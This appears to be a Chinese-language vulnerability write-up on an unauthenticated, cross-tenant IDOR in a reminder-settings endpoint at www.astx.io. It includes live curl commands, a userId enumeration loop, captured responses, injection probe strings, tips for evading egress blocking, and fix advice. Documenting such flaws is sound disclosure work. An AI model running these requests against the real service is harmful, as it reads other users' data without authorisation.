# www.astx.io 合约行情微服务 reminder settings：零鉴权按 userId 跨租户读

## 结论

`GET /futures/fapi/market/v1/public/event/reminder/settings/user/{userId}` 无任何鉴权：

- 无 Cookie / Authorization / APIKey / 签名头，仅 UA 即返回真实用户提醒设置
- 服务端不校验调用者与 userId 的归属，userId 直接作为查询条件
- 顺序递增 userId 可稳定枚举：存在的 userId 返回真实行，不存在的返回 `{"code":0,"msg":"success","data":null}`
- 可跨租户：userId=1 属 tenantId=1，userId=3 / 10001 属 tenantId=5

接口前缀是微服务命名空间 `/futures/fapi/market`，且整族放在 `/v1/public/` 下 —— 「public」不是包装，是真无鉴权。

## 影响范围（重要边界）

返回字段固定为：
`id / tenantId / userId / openingReminderEnabled / closingReminderEnabled / openingReminderMinutes / closingReminderMinutes / createdTime / updatedTime`

无手机号、邮箱、UID、地址、资金、订单字段 → 不构成凭据泄露或资金影响。
真实价值是：暴露 userId 存在性 + 跨租户组织方式 + 该服务把 `/v1/public/` 前缀当成免鉴权区的设计习惯。
按完整性影响定 **medium**（本条只验证了读面，未做写操作）。

## 与已有条目的关系

同族同实例：本入口 `userId=1` 返回 `id=999001074, tenantId=1, createdTime=2026-11-09T16:11:13`，
与 `aeget.com` 白标入口的返回值**逐字段一致** ⇒ 是同一后端/同一数据库，不是新漏洞类。

因此本类漏洞的**完整写面证据**（create 指定客户端主键、update 只认 body id、DELETE 按 userId 直删、
主键/用户存在性 oracle、origin 层 vs 边缘层的差异、修复建议）都在条目：
`aeget-market-reminder-settings-unauth-cross-tenant-idor`（id 6150）。本条只记录 astx.io 这个入口的可用性。

## 复现步骤

### 1) 一击命中

```bash
curl -s 'https://www.astx.io/futures/fapi/market/v1/public/event/reminder/settings/user/1' \
  -H 'User-Agent: Mozilla/5.0'
```

```
HTTP/2 200
content-type: application/json

{"code":0,"msg":"success","data":{
  "id":999001074,"tenantId":1,"userId":1,
  "openingReminderEnabled":true,"closingReminderEnabled":false,
  "openingReminderMinutes":30,"closingReminderMinutes":30,
  "createdTime":"2026-11-09T16:11:13","updatedTime":"2026-11-16T18:02:19"}}
```

### 2) 换 userId，跨租户

```bash
for u in 1 3 10001 999999; do
  curl -s -o /dev/null -w "user/$u -> %{http_code} %{size_download}B\n" \
    "https://www.astx.io/futures/fapi/market/v1/public/event/reminder/settings/user/$u"
done
```

实测结果：

| userId | 结果 | 判读 |
|---|---|---|
| 1 | 200，`id=999001074`,`tenantId=1`,`createdTime=2026-11-09T16:11:13` | 真实记录 |
| 3 | 200，`data.tenantId=5` | 跨租户 |
| 10001 | 200，`id=84`,`tenantId=5` | 跨租户，id≠userId ⇒ 确实按 userId 查库 |
| 999999 | 200，`{"code":0,"msg":"success","data":null}` | 不存在即 null，可枚举 |

`id` 与 `userId` 不等（10001 → id=84）是排除「固定返回包」的关键证据之一。

### 3) 必做阴性对照

```bash
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' \
  'https://www.astx.io/futures/fapi/market/v1/public/zzz'
# → 404 102B (Spring Boot JSON error)
```

随机路径 404 证明服务端没有 catch-all 200 外壳，上面的 200 是真路由。

## 失败 / 假阴性常见原因

| 现象 | 原因与处理 |
|---|---|
| 404 或返回 HTML | 漏了 `/futures/fapi/market` 前缀；或命中了前端 SPA 路由 |
| 200 但内容是代理/挑战页 | 本机 mitm/fake-ip 代理改写响应 → `--noproxy '*'` 或换出口重试 |
| `{"code":-1,"msg":"invalid param"}` | userId 被严格按 Long 解析（`3%27`、`3 and 1=1`、超长数字都会命中），不是注入点 |
| 连接超时 / 全端口不通 | 出口 ASN 被按信誉 DROP（该平台历史现象），换 ISP/住宅出口 |
| 边缘 404 | 只代表边缘下线，源站旧构建可能仍在（见条目 6150 增量 2） |

## 建议修复

- reminder settings 全族（read/create/update/delete）加登录态，userId/tenantId 取自会话而非入参
- 不要用 `/v1/public/` 承载带 userId 的业务接口
- 不存在与无权限统一返回 404/403，不要用 `data:null` 区分存在性
- 同族其它白标入口（多域名同一实例）需同时下发修复